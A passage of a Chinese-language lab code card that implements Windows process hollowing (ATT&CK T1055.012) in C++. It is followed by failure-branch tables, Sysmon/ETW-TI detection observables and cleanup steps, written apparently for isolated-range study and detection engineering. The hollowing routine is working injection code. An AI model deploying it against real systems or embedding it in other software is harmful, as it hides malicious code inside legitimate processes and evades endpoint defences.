    // 句柄交给 ProcessGuard：之后任何失败返回都会自动终止尚未恢复的子进程并关闭句柄。
    ProcessGuard guard; guard.hProcess = pi.hProcess; guard.hThread = pi.hThread;  // 句柄所有权移交守卫
    emit_log("INFO", "create.suspended", 0, "host created suspended: pid=" +  // 记录 PID/TID 便于与系统进程事件关联
             std::to_string(pi.dwProcessId) + " tid=" + std::to_string(pi.dwThreadId));  // msg 含 pid 与 tid

    // NtQueryInformationProcess(0)：缓冲区需 0x30 字节，不足返回 STATUS_INFO_LENGTH_MISMATCH(0xC0000004)。
    MyPbi pbi{}; ULONG ret = 0;  // PBI 缓冲清零；ret 接收实际返回长度
    NTSTATUS st = api.query(guard.hProcess, kProcessBasicInformation, &pbi, sizeof(pbi), &ret);  // 查询 ProcessBasicInformation(=0) 获取 PebBaseAddress
    // 成功条件：NTSTATUS 为 0、返回长度等于 0x30 且 PebBaseAddress 非空，否则失败。
    if (st != kOk || ret != sizeof(pbi) || !pbi.PebBaseAddress) {  // 三项同时满足才算成功
        int rc = nt_rc(st);  // NTSTATUS 归类：权限 4，其他 2
        return fail(rc, "pbi.ok", "NtQueryInformationProcess failed: " + nt_err(st) +  // pbi.ok 仅用于失败分支的 ERROR 事件，msg 含 ntstatus 与 ret
                    " ret=" + std::to_string(ret), rc == 4 ? "E_PERM" : "E_INTERNAL");  // rc==4 用 E_PERM，否则 E_INTERNAL
    }
    // NtReadVirtualMemory：读子进程 PEB+0x10 的 ImageBaseAddress(8B)；此调用需要 PROCESS_VM_READ(0x10)。
    PVOID host_base = nullptr; SIZE_T got = 0;  // 存放读出的 ImageBaseAddress 与实读字节数
    PVOID field = static_cast<BYTE*>(pbi.PebBaseAddress) + kPebImageBaseOffsetX64;  // 读取地址 = PebBaseAddress + 0x10（x64 PEB 的 ImageBaseAddress 偏移）
    st = api.read(guard.hProcess, field, &host_base, sizeof(host_base), &got);  // 从子进程读取 8 字节指针到 host_base
    if (st != kOk || got != sizeof(host_base) || !host_base) {  // 必须成功、读满 8 字节且地址非空
        int rc = nt_rc(st);  // NTSTATUS 归类
        return fail(rc, "peb.read", "NtReadVirtualMemory(PEB+0x10) failed: " + nt_err(st),  // peb.read 失败事件带 ntstatus
                    rc == 4 ? "E_PERM" : "E_INTERNAL");  // 选择短码
    }
    // 宿主原基址即后续写入目标；记录 PEB 地址与读出的 ImageBaseAddress。
    const uint64_t target = reinterpret_cast<uint64_t>(host_base);  // 宿主原映像基址，即后续远程分配与写入的目标基址
    emit_log("INFO", "peb.read", 0, "PEB ImageBaseAddress read: peb=" +  // 记录 PEB 地址与读出的 ImageBaseAddress
             hex64(reinterpret_cast<uint64_t>(pbi.PebBaseAddress)) + " image_base=" + hex64(target));

    // NtUnmapViewOfSection：解除宿主原映像；STATUS_NOT_MAPPED_VIEW(0xC0000019) 等均按失败处理。
    st = api.unmap(guard.hProcess, host_base);  // 解除宿主原映像映射；失败不回退为原地覆盖
    if (st != kOk) {  // 任何非 STATUS_SUCCESS 都失败（含 STATUS_NOT_MAPPED_VIEW）
        int rc = nt_rc(st);  // NTSTATUS 归类
        return fail(rc, "unmap.ok", "NtUnmapViewOfSection failed: " + nt_err(st) +  // unmap.ok 失败事件带 ntstatus 并标注 NOT_MAPPED_VIEW
                    (st == kNotMappedView ? " (STATUS_NOT_MAPPED_VIEW)" : ""),
                    rc == 4 ? "E_PERM" : "E_INTERNAL");  // 选择短码
    }
    // VirtualAllocEx：在原基址申请 SizeOfImage，需 PROCESS_VM_OPERATION(0x8)。
    LPVOID alloc = VirtualAllocEx(guard.hProcess, host_base, pp.size_of_image,  // 在宿主原基址申请 SizeOfImage，先 PAGE_READWRITE 便于写入
                                  MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);  // 提交并保留整段内存
    if (!alloc) {  // VirtualAllocEx 失败：记录 Win32 错误码
        e = GetLastError(); int rc = (e == ERROR_ACCESS_DENIED) ? 4 : 2;  // 拒绝访问归 4，其余归 2
        return fail(rc, "alloc.ok", "VirtualAllocEx failed: " + win_err(e), rc == 4 ? "E_PERM" : "E_INTERNAL");  // alloc.ok 失败事件
    }
    // 登记远程分配基址供守卫释放；返回地址必须等于宿主原基址，否则拒绝跨基址改写。
    guard.remote = alloc;  // 先登记远程基址，保证基址不符时守卫仍能释放
    if (alloc != host_base) return fail(2, "alloc.ok", "VirtualAllocEx base changed: " +  // 返回地址不等于宿主原基址即失败：不做跨基址改写
                                       hex64(reinterpret_cast<uint64_t>(alloc)), "E_INTERNAL");  // 退出 2/E_INTERNAL，msg 记录实际返回地址
    emit_log("INFO", "unmap.ok", 0, "original image unmapped and replaced allocation at " + hex64(target));  // 成功事件沿用 unmap.ok，报告原基址已被替换分配

    // 在本地拼装目标映像（含跨基址重定位）；失败按 E_VERIFY(3)。
    std::vector<uint8_t> img;  // 本地映像缓冲
    if (!build_image(payload_file, pp, target, img, err)) return fail(3, "image.ready", err, "E_VERIFY");  // 拼装与重定位失败：退出 3/E_VERIFY
    emit_log("INFO", "image.ready", 0, "local image built: delta=" +  // 记录本地映像已就绪与重定位 delta
             std::to_string(static_cast<int64_t>(target) - static_cast<int64_t>(pp.image_base)));  // delta 用有符号差值打印

    // WriteProcessMemory：先 PE 头（SizeOfHeaders），再逐节；需 PROCESS_VM_WRITE|VM_OPERATION(0x28)。
    BYTE* base = static_cast<BYTE*>(host_base); SIZE_T written = 0;  // 远程基址指针与写入字节数
    if (!WriteProcessMemory(guard.hProcess, base, img.data(), pp.size_of_headers, &written) ||  // 先写 PE 头（SizeOfHeaders 字节，覆盖 DOS/NT 头与节表）
        written != pp.size_of_headers) {  // API 失败或短写都进入错误分支
        e = GetLastError(); int rc = (e == ERROR_ACCESS_DENIED) ? 4 : (written != pp.size_of_headers ? 3 : 2);  // 分类：拒绝访问 4、短写 3、其他 2
        return fail(rc, "write.headers", "PE headers write failed: " + win_err(e) +  // write.headers 失败事件带 win32 错误码与已写字节数
                    " written=" + std::to_string(written), rc == 4 ? "E_PERM" : (rc == 3 ? "E_VERIFY" : "E_INTERNAL"));  // 选择短码
    }
    emit_log("INFO", "write.headers", 0, "PE headers written", static_cast<long long>(written));  // 记录 PE 头写入字节数
    // 按节循环写入远程；跨度按对齐向上取整，覆盖 BSS 与对齐填充。
    for (const auto& sh : pp.sections) {
        uint64_t span = align_up(std::max<uint64_t>(sh.VirtualSize, sh.SizeOfRawData), pp.sec_align);  // 节跨度按节对齐向上取整
        if (span > pp.size_of_image - sh.VirtualAddress) span = pp.size_of_image - sh.VirtualAddress;  // 防御性截断到 SizeOfImage 末尾
        if (!span) continue;  // 空节跳过
        // 写入失败或短写分类：拒绝访问 4、短写 3、其他 2，并记 write.section 事件。
        if (!WriteProcessMemory(guard.hProcess, base + sh.VirtualAddress,
                                img.data() + sh.VirtualAddress, static_cast<SIZE_T>(span), &written) ||  // 写入长度 span，数据来自本地映像缓冲
            written != span) {  // API 失败或短写
            e = GetLastError(); int rc = (e == ERROR_ACCESS_DENIED) ? 4 : (written != span ? 3 : 2);  // 分类同头部写入
            return fail(rc, "write.section", "section write failed: rva=" + hex64(sh.VirtualAddress) +  // write.section 失败事件带节 RVA 与 win32 错误码
                        " " + win_err(e), rc == 4 ? "E_PERM" : (rc == 3 ? "E_VERIFY" : "E_INTERNAL"));  // 选择短码
        }
    }
    // 保护降权：头 PAGE_READONLY，各节按 IMAGE_SCN_MEM_* 设置，避免留下 RWX 私有页；随后刷新指令缓存。
    DWORD old = 0;
    if (!VirtualProtectEx(guard.hProcess, base, pp.size_of_headers, PAGE_READONLY, &old))  // 先降头保护到 PAGE_READONLY（old 接收旧保护，不再恢复）
        return fail(2, "protect.ok", "VirtualProtectEx(headers) failed: " + win_err(GetLastError()), "E_INTERNAL");  // 头保护失败按 E_INTERNAL(2)
    // 逐节 VirtualProtectEx 降权；任一节失败按 E_INTERNAL(2)，由守卫清理子进程。
    for (const auto& sh : pp.sections) {
        uint64_t span = align_up(std::max<uint64_t>(sh.VirtualSize, sh.SizeOfRawData), pp.sec_align);  // 每节跨度与写入阶段一致
        if (span > pp.size_of_image - sh.VirtualAddress) span = pp.size_of_image - sh.VirtualAddress;  // 防御性截断
        if (span && !VirtualProtectEx(guard.hProcess, base + sh.VirtualAddress,  // 设置该节保护（span 为 0 时跳过）
                                      static_cast<SIZE_T>(span), section_protect(sh.Characteristics), &old))  // section_protect 按节特征映射 PAGE_*，不留下多余可执行权限
            return fail(2, "protect.ok", "VirtualProtectEx(section) failed: " + win_err(GetLastError()), "E_INTERNAL");  // 任一节保护失败按 E_INTERNAL(2) 返回，由守卫清理子进程
    }
    FlushInstructionCache(guard.hProcess, base, pp.size_of_image);  // 刷新目标进程指令缓存（不检查返回值）
    emit_log("INFO", "flush.ok", 0, "section protections applied and instruction cache flushed");  // 记录保护与缓存刷新完成

    // 取主线程上下文，写 Rcx = 基址 + AddressOfEntryPoint(EA)，再 ResumeThread。
    CONTEXT ctx{}; ctx.ContextFlags = CONTEXT_FULL;  // 清零 CONTEXT 并请求完整上下文
    if (!GetThreadContext(guard.hThread, &ctx))  // 读取挂起主线程上下文
        return fail(2, "context.ok", "GetThreadContext failed: " + win_err(GetLastError()), "E_INTERNAL");  // 读取失败按 E_INTERNAL(2)
    const uint64_t entry = target + pp.entry_rva;  // 入口地址 = 宿主原基址 + 入口 RVA
    ctx.Rcx = static_cast<DWORD64>(entry); // x64 经典写法：Rcx 承载用户态启动入口地址
    // 写回上下文后恢复主线程；SetThreadContext 失败与 ResumeThread 失败均按 E_INTERNAL(2)。
    if (!SetThreadContext(guard.hThread, &ctx))  // 入口地址写入 Rcx 后写回线程上下文
        return fail(2, "context.ok", "SetThreadContext failed: " + win_err(GetLastError()), "E_INTERNAL");  // 写回失败按 E_INTERNAL(2)；此时进程仍挂起，守卫可清理
    DWORD prev = ResumeThread(guard.hThread); // 返回旧挂起计数，预期 1；-1 表示失败
    if (prev == static_cast<DWORD>(-1))  // ResumeThread 返回 (DWORD)-1 表示失败
        return fail(2, "thread.resumed", "ResumeThread failed: " + win_err(GetLastError()), "E_INTERNAL");  // 失败按 E_INTERNAL(2)，守卫终止挂起子进程
    guard.resumed = true; // 之后由等待分支负责终止测试子进程，守卫不再干预
    // 守卫仍持有进程句柄；成功退出时作用域析构关闭 hThread/hProcess。
    emit_log("INFO", "thread.resumed", 0, "main thread resumed: entry=" + hex64(entry) +  // 记录入口地址与旧挂起计数
             " prev_suspend_count=" + std::to_string(prev));

    // 恢复后等待子进程退出；WAIT_OBJECT_0 时取退出码，超时或等待失败则终止自建测试子进程。
    DWORD wr = WaitForSingleObject(guard.hProcess, o.wait_ms);
    if (wr == WAIT_OBJECT_0) {  // 等待成功：子进程已终止
        DWORD code = 0;  // 退出码变量
        // 子进程终止后读取退出码；读取失败按 E_INTERNAL(2)。
        if (!GetExitCodeProcess(guard.hProcess, &code))
            return fail(2, "process.exited", "GetExitCodeProcess failed: " + win_err(GetLastError()), "E_INTERNAL");  // 读取失败按 E_INTERNAL(2)
        // 退出码 0 记成功 rc=0；非 0 记 INFO 日志但 rc=2，并附加 E_INTERNAL 原因。
        emit_log("INFO", "process.exited", code == 0 ? 0 : 2,
                 "child exited: exit_code=" + std::to_string(code),  // msg 带退出码
                 code == 0 ? "" : err_code("E_INTERNAL", "payload exit_code != 0"));  // 非 0 退出码额外写 E_INTERNAL 原因
        return code == 0 ? 0 : 2;  // 退出码 0 返回 0，否则返回 2（E_INTERNAL）
    }
    // 等待超时或失败：终止本卡挂起创建的测试子进程，避免残留受篡改进程。
    e = GetLastError();  // 保存等待失败/超时的 Win32 错误码
    // 超时或等待失败：显式 TerminateProcess 并等待回收测试子进程，再写 terminate.ok 并返回 2。
    TerminateProcess(guard.hProcess, 1);
    WaitForSingleObject(guard.hProcess, 5000);  // 最多等 5 秒回收
    return fail(2, "terminate.ok", "child did not exit within wait_ms; terminated own test child: " +  // terminate.ok 失败事件：rc=2，msg 说明未在 wait_ms 内退出并已终止测试子进程
                win_err(e), wr == WAIT_TIMEOUT ? "E_TIMEOUT" : "E_INTERNAL");  // 短码按超时 E_TIMEOUT 或其他 E_INTERNAL
}

// 匿名命名空间结束：以上全部实现仅在本翻译单元内可见。
} // namespace
```
条件：见卡头前提；本段另需 `<HOST_EXE>` 与 `<PAYLOAD_PE>` 为自备无害 AMD64 PE32+ 测试文件且不在系统目录，载荷无外部导入/延迟导入/CLR 头，跨基址时保留 `.reloc`；仅对已授权隔离靶场中由本程序挂起创建的自备测试子进程操作。
检测/噪声：成功或失败均可能产生 Sysmon 1/4688（挂起创建子进程）、10（打开子进程句柄并读写/分配/改上下文）、25（ProcessTampering，受 Sysmon 版本与配置影响）；解映射、远程写内存、改线程上下文与恢复线程还会被 ETW-TI 或内核回调类 EDR 观测，未启用对应能力时不可见。

### 11. 程序入口、帮助与异常兜底

`main` 调用 `merge_config` 合并并校验配置，处理 `--help` 打印用法后退出 0，把 UTF-8 路径转成 UTF-16、输出 `config.loaded`，再按 `--selftest` 分派到离线自检或 `run_hollow`。配置失败按返回码 1/3 退出，异常兜底写 `fatal` 并退出 2（`E_INTERNAL`）；`--help` 与成功路径退出 0。

```cpp
// ProcessHollowing.cpp 第 11/11 段：程序入口、帮助与异常兜底
// main：程序入口。调用 merge_config 合并四层配置并校验，处理 --help，把 UTF-8 路径转为 UTF-16 后
// 输出 config.loaded，再按 --selftest 分派到离线自检或主注入流程。
// 返回 --help 为 0；配置合并不通过为 1 或 3；自检/主流程的 0–4 原样透传；未捕获异常兜底为 2（E_INTERNAL）。
// 失败分支都会向 stderr 写一条 fatal 日志；不在此函数内直接操作任何进程。
int main(int argc, char** argv) {
    Options o; std::string err;  // 选项与错误文本缓冲
    // 第一步：合并配置；返回值 0 可能是成功，也可能是仅请求 --help。
    int ec = merge_config(argc, argv, o, err);
    if (ec) {  // 合并失败：写 fatal 日志并返回 1 或 3
        emit_log("ERROR", "fatal", ec,  // fatal 事件名用于与阶段事件区分
                 err.empty() ? std::string("config failed") : err,  // err 为空时使用占位说明
                 err.empty() ? std::string("") : err);  // err 字段写同一文本（为空时 emit_log 不输出 err）
        return ec;  // 原样返回配置阶段退出码
    }
    // --help：打印用法后退出 0，不校验 host/payload，也不创建进程。
    if (o.help) {
        std::printf("Usage: ProcessHollowing [--host PATH] [--payload PATH] [--config PATH] "  // 用法文本包含选项范围与安全边界说明
                    "[--log-level DEBUG|INFO|WARN|ERROR] [--wait-ms 100..600000] [--selftest] [--help]\n"
                    "Config priority: CLI > CSKF_* env > JSON > compile-time macro defaults.\n"
                    "Only self-provided harmless AMD64 PE32+ test files in a lab directory.\n");
        return 0;  // 帮助路径成功退出
    }
    // 第二步：把已校验的 UTF-8 路径转成 UTF-16 供宽字符 API 使用；理论上已校验，失败仍兜底退出 1。
    std::wstring hw, pw;
    if (!utf8_to_wide(o.host, hw) || !utf8_to_wide(o.payload, pw)) {  // 任一转换失败（配置阶段已查过 UTF-8，此处为兜底）
        emit_log("ERROR", "fatal", 1, "invalid UTF-8 path", err_code("E_ARG", "utf8_to_wide")); return 1;  // 记 fatal（E_ARG）并退出 1
    }
    // 第三步：记录合并后的配置摘要（不含配置原文与凭据），再分派到自检或主流程。
    emit_log("INFO", "config.loaded", 0, "config loaded: host=" + o.host +
             " payload=" + o.payload + " wait_ms=" + std::to_string(o.wait_ms) +  // 记录路径、等待毫秒、日志级别与 selftest 标记
             " log_level=" + o.log + (o.selftest ? " selftest=1" : " selftest=0"));  // selftest=1/0 反映分派目标
    // 异常兜底：任何未捕获的 std::exception 或未知异常都按 E_INTERNAL 退出 2；主流程正常失败已在内部处理。
    try {
        return o.selftest ? run_selftest(o, hw, pw) : run_hollow(o, hw, pw);  // 选择离线自检或主注入流程
    } catch (const std::exception& ex) {  // 捕获标准异常
        emit_log("ERROR", "fatal", 2, std::string("unexpected exception: ") + ex.what(),  // std::exception 兜底：写 fatal 并退出 2
                 err_code("E_INTERNAL", "exception")); return 2;
    } catch (...) {  // 捕获任意其他异常
        emit_log("ERROR", "fatal", 2, "unexpected non-standard exception",  // 未知异常同样按 E_INTERNAL 退出 2
                 err_code("E_INTERNAL", "exception")); return 2;  // 不输出未知异常内容
    }
}
```
条件：见卡头前提；本段另需控制台或 `stderr` 可写以输出帮助与日志；正式运行须由命令行、环境变量或 JSON 显式提供 `<HOST_EXE>` 与 `<PAYLOAD_PE>`。
检测/噪声：工具进程启动会产生 Sysmon 1/4688 记录，命令行含 `--host`/`--payload`/`--wait-ms` 等参数；`stderr` 上的 JSON Lines 事件可与子进程 PID 及主机遥测对齐，`--help` 与参数错误分支不创建子进程。

## 预期行为与失败分支

正常链路：`merge_config` 合并四层配置并校验（`config.loaded`）→ 读取并校验 `<HOST_EXE>`/`<PAYLOAD_PE>` 的 DOS/NT 签名、PE32+/AMD64、节表与 `SizeOfImage`（`pe.payload`）→ 解析 ntdll 三个导出 → `CreateProcessW(CREATE_SUSPENDED)`（`create.suspended`）→ `NtQueryInformationProcess(ProcessBasicInformation)` 取 `PebBaseAddress`（`pbi.ok`）→ `NtReadVirtualMemory(PEB+0x10)` 读 `ImageBaseAddress`（`peb.read`）→ `NtUnmapViewOfSection`（`unmap.ok`）→ `VirtualAllocEx(原基址, SizeOfImage, PAGE_READWRITE)` → 本地拼装与按 `.reloc` 重定位（`image.ready`）→ `WriteProcessMemory` 写 PE 头与各节（`write.headers`、`write.section`）→ `VirtualProtectEx` 按节降权与 `FlushInstructionCache`（`flush.ok`）→ `GetThreadContext`/`SetThreadContext(Rcx=EA)`（`context.ok`）→ `ResumeThread`（`thread.resumed`）→ `WaitForSingleObject` + `GetExitCodeProcess`（`process.exited`）→ 守卫关闭线程与进程句柄，退出 0。自备测试载荷正常退出（退出码 0）时进程退出 0；载荷返回非 0 时记 `process.exited` 并退出 2。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 命令行未知参数、缺值、`--wait-ms` 非整数或越界 | 合并阶段拒绝，不创建子进程 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在或不可读 | 合并阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| JSON 语法错误、BOM、重复键、顶层非对象、非 UTF-8、超 1 MiB 或尾随内容 | 读配置阶段拒绝 | 3 | `E_JSON`（`fatal`） |
| JSON 字段类型不符（应为字符串却给数字等） | 合并阶段拒绝 | 3 | `E_VERIFY`（`fatal`） |
| 未显式提供 `<HOST_EXE>` 或 `<PAYLOAD_PE>`，仅靠编译期占位符默认值 | 校验阶段拒绝 | 1 | `E_ARG`（`fatal`） |
| 路径超 260 字符、非法 UTF-8、两路径相同，或位于系统目录/Program Files | 护栏拒绝，不读取 PE、不创建子进程 | 1 | `E_ARG`（`fatal`） |
| 文件不存在、不可读或超过 64 MiB | 读文件阶段拒绝 | 1 | `E_NOT_FOUND`（`fatal`） |
| DOS/NT 签名错误、`e_lfanew` 越界、非 PE32+/AMD64、DLL、`SizeOfImage` 不合理、节表越界或入口 RVA 越界 | PE 头校验拒绝，不创建子进程 | 3 | `E_VERIFY`（`fatal`） |
| `<PAYLOAD_PE>` 含导入目录、延迟导入或 CLR 头 | 拒绝加载并提示需提供无外部导入的最小测试 PE | 3 | `E_VERIFY`（`fatal`） |
| 跨基址（`delta != 0`）但无重定位表、已剥离重定位或含不支持的重定位类型 | 本地映像拼装阶段拒绝，随后终止挂起子进程 | 3 | `E_VERIFY`（`image.ready`） |
| `CreateProcessW` 返回 `ERROR_ACCESS_DENIED` | 记失败退出，无子进程产生 | 4 | `E_PERM`（`create.suspended`） |
| `NtQueryInformationProcess`/`NtReadVirtualMemory` 返回 `STATUS_ACCESS_DENIED` 或 `STATUS_INVALID_HANDLE` | 守卫 `TerminateProcess` 已挂起子进程并等待回收，关闭句柄 | 4 | `E_PERM` |
| `NtUnmapViewOfSection` 返回 `STATUS_NOT_MAPPED_VIEW`（`0xC0000019`）或其他非成功 NTSTATUS | 不继续分配与写入；守卫终止挂起子进程 | 2 或 4（拒绝访问时） | `E_INTERNAL`/`E_PERM`（`unmap.ok`） |
| `VirtualAllocEx` 失败或返回地址不等于原基址 | 拒绝跨基址写入；释放已分配页；守卫终止挂起子进程 | 4（拒绝访问）或 2 | `E_PERM`/`E_INTERNAL`（`alloc.ok`） |
| `WriteProcessMemory` 失败或短写 | 释放远程页；守卫终止挂起子进程 | 4（拒绝访问）、3（短写）或 2 | `E_PERM`/`E_VERIFY`/`E_INTERNAL` |
| `VirtualProtectEx`、`GetThreadContext`、`SetThreadContext` 或 `ResumeThread` 失败 | 释放远程页；因尚未 `ResumeThread`，守卫 `TerminateProcess` 挂起子进程 | 2 或 4（拒绝访问时） | `E_INTERNAL`/`E_PERM` |
| 子进程启用 CFG/CET/ACG 等缓解策略 | 私有可执行页写入或执行可能被策略拦截，本卡未在启用该类策略的目标上实测 | 2（或按实际错误） | `E_INTERNAL` |
| `WaitForSingleObject` 超时或失败 | 记 WARN，`TerminateProcess` 本卡创建的测试子进程并等待回收，不留受篡改测试进程 | 2 | `E_TIMEOUT`（超时）/`E_INTERNAL`（`terminate.ok`） |
| 子进程正常退出但退出码非 0 | 记 `process.exited` 及退出码，按失败返回 | 2 | `E_INTERNAL` |
| `--selftest` | 只校验配置、路径与 PE 头并输出样例日志行，不调用 `CreateProcessW`、不接触任何进程 | 0/1/3 | `selftest.begin`/`selftest.log`/`selftest.ok` |

## 对应检测观测

以下观测点按 Microsoft Learn、Sysinternals Sysmon 说明与库内检测资料整理；本卡只做静态撰写与核对，未编译、未运行注入代码，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命名以 `sysmon64 -s` 输出和部署配置为准，命中条件与阈值需在隔离靶场核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[进程幽灵化-hollowing 家族拆解注释](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)。

- **Sysmon 事件 ID 25（ProcessTampering）**：`Microsoft-Windows-Sysmon/Operational`，Sysmon 13.0 / schema 4.50 引入，用于发现 hollow 与 herpaderp 一类进程映像变更。字段含 `RuleName`、`UtcTime`、`ProcessGuid`、`ProcessId`、`Image`、`Type`、`User`；`Type` 常见值为 `Image is replaced`（另有 `Image is locked`、`File is locked` 等表述，以实际 schema 为准）。本卡调用 `NtUnmapViewOfSection` 并写入新 PE 后可触发该事件，`Image` 为 `<HOST_EXE>` 的路径；事件不含命令行、父进程与哈希，需用 `ProcessGuid` 关联事件 1/7/8/10。库内 [25_process_tampering/include_all.xml](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/25_process_tampering/include_all.xml) 以 `<ProcessTampering onmatch="exclude"></ProcessTampering>` 采集全部事件，`exclude_unknown_process.xml` 等提供按 `Image` 排除噪声的示例；Sysmon 官方说明见 [SysinternalsSysmon说明/可读原文.md](../../../../参考资料/引用原文/SysinternalsSysmon说明/可读原文.md) 的 Event ID 25 一节。误报与盲区：浏览器、开发工具和更新器可能触发事件 25；并非所有镂空变体都会被检出，规则排除项会成为盲区（库内 `进程注入家族：检测映射` 第 1、2、5 节）。
- **Sysmon 事件 ID 1（ProcessCreate）与安全日志 4688**：进程创建时记录 `ProcessGuid`、`ProcessId`、`Image`、`ParentImage`、`ParentProcessId`、`CommandLine`、`Hashes`、`OriginalFileName`、`User` 等；4688 需开启「审核进程创建」及命令行采集。本卡创建的子进程 `Image`/`CommandLine` 指向 `<HOST_EXE>`，进程创建瞬间其磁盘映像与哈希都是宿主本身；`CREATE_SUSPENDED` 在事件 1/4688 中不直接体现，事件 25 与后续内存取证才能揭示替换。库内 [Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md) 记录了 4688 与 Sysmon 1 的分工。
- **Sysmon 事件 ID 8（CreateRemoteThread）与 10（ProcessAccess）**：本卡不调用 `CreateRemoteThread`，正常路径不产生事件 8；若出现事件 8，说明存在其它注入行为，应另行排查。事件 10 记录打开进程时的 `SourceImage`、`SourceProcessId`、`TargetImage`、`TargetProcessId`、`GrantedAccess`、`CallTrace` 等：本卡对子进程的操作涉及 `PROCESS_VM_READ`（`0x10`）、`PROCESS_VM_OPERATION`（`0x8`）、`PROCESS_VM_WRITE`（`0x20`）权限组合与父进程写子进程的 `CallTrace`，是关联线索。注意 `CreateProcessW` 返回的句柄本身是否产生 Sysmon 10 需按实际采集核对（写卡时回填）。
- **4688 与模块加载差异、映像路径与内存内容不符**：进程列表、`QueryFullProcessImageNameW`/`GetProcessImageFileName` 与 `Image` 字段显示 `<HOST_EXE>` 路径，Sysmon 1 记录的 `Hashes` 对应宿主磁盘文件；而内存中 `PEB.ImageBaseAddress` 处的 DOS/NT 头、节内容、入口点与 `<PAYLOAD_PE>` 一致，磁盘哈希与内存映像哈希不符。由于本卡不走 `LoadLibrary`，载荷不会进入该进程模块列表，也不产生对应的 Sysmon 7 `ImageLoad`（除非 `<PAYLOAD_PE>` 自身在恢复后动态加载模块），因此「模块列表缺少与入口代码对应的映像」与「进程路径指向的文件哈希和内存代码不匹配」是核心判据。库内 [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 第 6 节给出 PEB/映像一致性验证思路。
- **ETW-TI 与内存侧遥测**：具备内核回调或 `Microsoft-Windows-Threat-Intelligence` 专用消费者能力的 EDR 可观测 `NtUnmapViewOfSection`、`NtAllocateVirtualMemory`、`NtWriteVirtualMemory`、`NtSetContextThread`、`NtResumeThread`；普通 Sysmon/ETW 会话收不到 ETW-TI。内存取证可比对 `VirtualQueryEx` 的 `MEM_PRIVATE` + `PAGE_EXECUTE*` 区间与原宿主映像节，本卡按节降权后仍会留下私有可执行页（与 `MEM_IMAGE` 类型不一致）。进程缓解策略（ACG/CET）对本卡私有可执行页的影响未在靶场实测（写卡时回填）。
- **本程序自产日志与命令行**：工具进程启动时有 Sysmon 1/4688，`CommandLine` 含 `--host`、`--payload`、`--wait-ms`；`stderr` JSON Lines 事件顺序可与主机遥测按时间与子进程 PID 对齐；程序不写目标磁盘文件、不建立网络连接、不写注册表、不创建服务或计划任务。
- **ATT&CK 回填**：`T1055.012`（Process Injection: Process Hollowing，父技术 `T1055` Process Injection，战术 Stealth/TA0005 与 Privilege Escalation/TA0004；[官方页](https://attack.mitre.org/techniques/T1055/012/)）。库内 [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md) 第 3 节记录 `Start-Hollow` 与 Go 变体的预期现象；[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md) 第 1 节给出 Process Hollowing 行。SIGMA/具体检测规则命中阈值、Sysmon 25 在本卡调用链上的实际触发条件与字段枚举：**写卡时回填**（未在本机实测）。

## 清理与回滚

- 程序内清理：失败且未 `ResumeThread` 时，守卫调用 `TerminateProcess(hProcess, 1)` + `WaitForSingleObject(hProcess, 5000)` 结束本卡挂起创建的子进程，释放远程页并关闭 `hThread`、`hProcess`；等待超时或失败时程序显式终止自建子进程。编译产生的可执行文件不提交入库。
- 手工复核与结束残留进程：若工具被强行终止，挂起子进程可能残留，按 PID 只结束本卡创建的测试子进程，例如 `taskkill /PID 1234 /F` 或 PowerShell `Stop-Process -Id 1234 -Force`（示例数字换成该子进程的实际 PID）；不要按映像名批量结束系统进程。结束后地址空间由系统回收。最稳妥做法是关闭隔离虚拟机并恢复测试前快照。
- 删除测试文件与日志：删除隔离靶场中的自备 `<HOST_EXE>`、`<PAYLOAD_PE>`、编译产物 `ProcessHollowing.exe` 与 `.obj`、临时配置 `cskf.json`、重定向的 `stderr` 日志与自检脚本；核对工作目录与仓库中只保留本卡 Markdown，没有二进制、PE 样本、日志与脚本。
- 清理环境变量与配置：PowerShell `Remove-Item Env:CSKF_HOST_EXE, Env:CSKF_PAYLOAD_PE, Env:CSKF_LOG_LEVEL, Env:CSKF_CONFIG`（或逐个 `Remove-Item Env:CSKF_*`），Bash `unset CSKF_HOST_EXE CSKF_PAYLOAD_PE CSKF_LOG_LEVEL CSKF_CONFIG`，并在新开 shell 中用 `Get-ChildItem Env:CSKF_*` 确认不存在。
- 恢复观测配置：若为采集事件临时调整过 Sysmon 配置，用 `sysmon64 -c` 加备份配置文件路径重新加载或恢复快照，删除采集到的 evtx 副本与临时日志，复核 Sysmon 配置与测试前一致、无本卡工具与测试子进程残留。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符表、四层配置注入、JSON Lines 日志字段、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-20 需求行、调用链与检测观测要求；本次只写卡文件，未改 README 与交接表。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-20 行。
- [免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录与相邻入口。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[进程幽灵化-hollowing 家族拆解注释](../../../内存与执行环境/进程注入家族/拆解注释/进程幽灵化-hollowing家族.md)：Process Hollowing 调用链与检测映射、ETW-TI 可见性边界、PEB/映像一致性验证。
